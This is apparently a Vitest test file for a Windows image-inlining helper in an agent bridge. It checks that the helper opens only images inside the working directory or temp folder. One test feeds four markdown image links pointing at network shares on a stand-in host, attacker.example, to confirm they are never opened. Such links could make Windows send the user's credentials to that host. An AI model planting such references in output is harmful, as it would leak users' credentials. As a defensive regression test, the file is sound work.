import { describe, expect, it, vi } from "vitest"

// The bridge on Windows: paths follow win32 rules, and every file the bridge
// would open is recorded instead of opened.
const PNG = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])
const PNG_DATA = `data:image/png;base64,${PNG.toString("base64")}`
const opened: string[] = []
let openFds = 0

vi.mock("node:path", async () => {
  const path = await vi.importActual<typeof import("node:path")>("node:path")
  return { ...path.win32, default: path.win32 }
})

vi.mock("node:os", async () => {
  const os = await vi.importActual<typeof import("node:os")>("node:os")
  return { ...os, tmpdir: () => "C:\\Temp" }
})

vi.mock("node:fs", async () => {
  const fs = await vi.importActual<typeof import("node:fs")>("node:fs")
  const path = await vi.importActual<typeof import("node:path")>("node:path")
  return {
    ...fs,
    realpathSync: (p: string) => {
      if (/^[\\/]{2}/.test(p)) opened.push(p)
      return path.win32.resolve(p)
    },
    lstatSync: (p: string) => {
      opened.push(p)
      return { isSymbolicLink: () => false, isFile: () => true }
    },
    openSync: (p: string) => {
      opened.push(p)
      openFds += 1
      return 42
    },
    fstatSync: () => ({ size: PNG.length, isFile: () => true }),
    readSync: (
      _fd: number,
      buffer: Buffer,
      offset: number,
      length: number,
      position: number | null,
    ) => {
      const start = position ?? 0
      if (start >= PNG.length) return 0
      const end = Math.min(PNG.length, start + length)
      PNG.copy(buffer, offset, start, end)
      return end - start
    },
    closeSync: () => {
      openFds -= 1
    },
  }
})

describe("inlineLocalImages on Windows", () => {
  it("never opens a path on another machine, which would hand it the user's credentials", async () => {
    // Given
    const { inlineLocalImages } = await import("../agent/localImages.js")
    const references = [
      "![a](\\\\attacker.example\\share\\a.png)",
      "![b](//attacker.example/share/b.png)",
      "![c](file://attacker.example/share/c.png)",
      "![d](%5C%5Cattacker.example%5Cshare%5Cd.png)",
    ].join(" ")

    // When a reply repeats them
    opened.length = 0
    const text = inlineLocalImages(references, "C:\\work")

    // Then none is opened, and they stay as written
    expect(opened).toEqual([])
    expect(text).toBe(references)
  })

  it("reads rooted drive images inside cwd or tmpdir and refuses drive-relative or outside paths", async () => {
    // Given
    const { inlineLocalImages } = await import("../agent/localImages.js")

    // When
    opened.length = 0
    openFds = 0
    const text = inlineLocalImages(
      "![a](C:\\work\\a.png) ![b](C:/work/b.png) ![t](C:\\Temp\\t.png) ![c](C:relative.png) ![out](D:\\outside\\secret.png)",
      "C:\\work",
    )

    // Then paths inside cwd or tmpdir are inlined; drive-relative and outside paths are never opened
    expect(opened.filter((p) => p.endsWith(".png"))).toEqual([
      "C:\\work\\a.png",
      "C:\\work\\a.png",
      "C:\\work\\b.png",
      "C:\\work\\b.png",
      "C:\\Temp\\t.png",
      "C:\\Temp\\t.png",
    ])
    expect(openFds).toBe(0)
    expect(text).toBe(
      `![a](${PNG_DATA}) ![b](${PNG_DATA}) ![t](${PNG_DATA}) ![c](C:relative.png) ![out](D:\\outside\\secret.png)`,
    )
  })

  it("still reads an image in the agent's folder", async () => {
    // Given
    const { inlineLocalImages } = await import("../agent/localImages.js")

    // When
    opened.length = 0
    openFds = 0
    const text = inlineLocalImages("![chart](out/chart.png)", "C:\\work")

    // Then
    expect(opened).toContain("C:\\work\\out\\chart.png")
    expect(openFds).toBe(0)
    expect(text).toBe(`![chart](${PNG_DATA})`)
  })
})
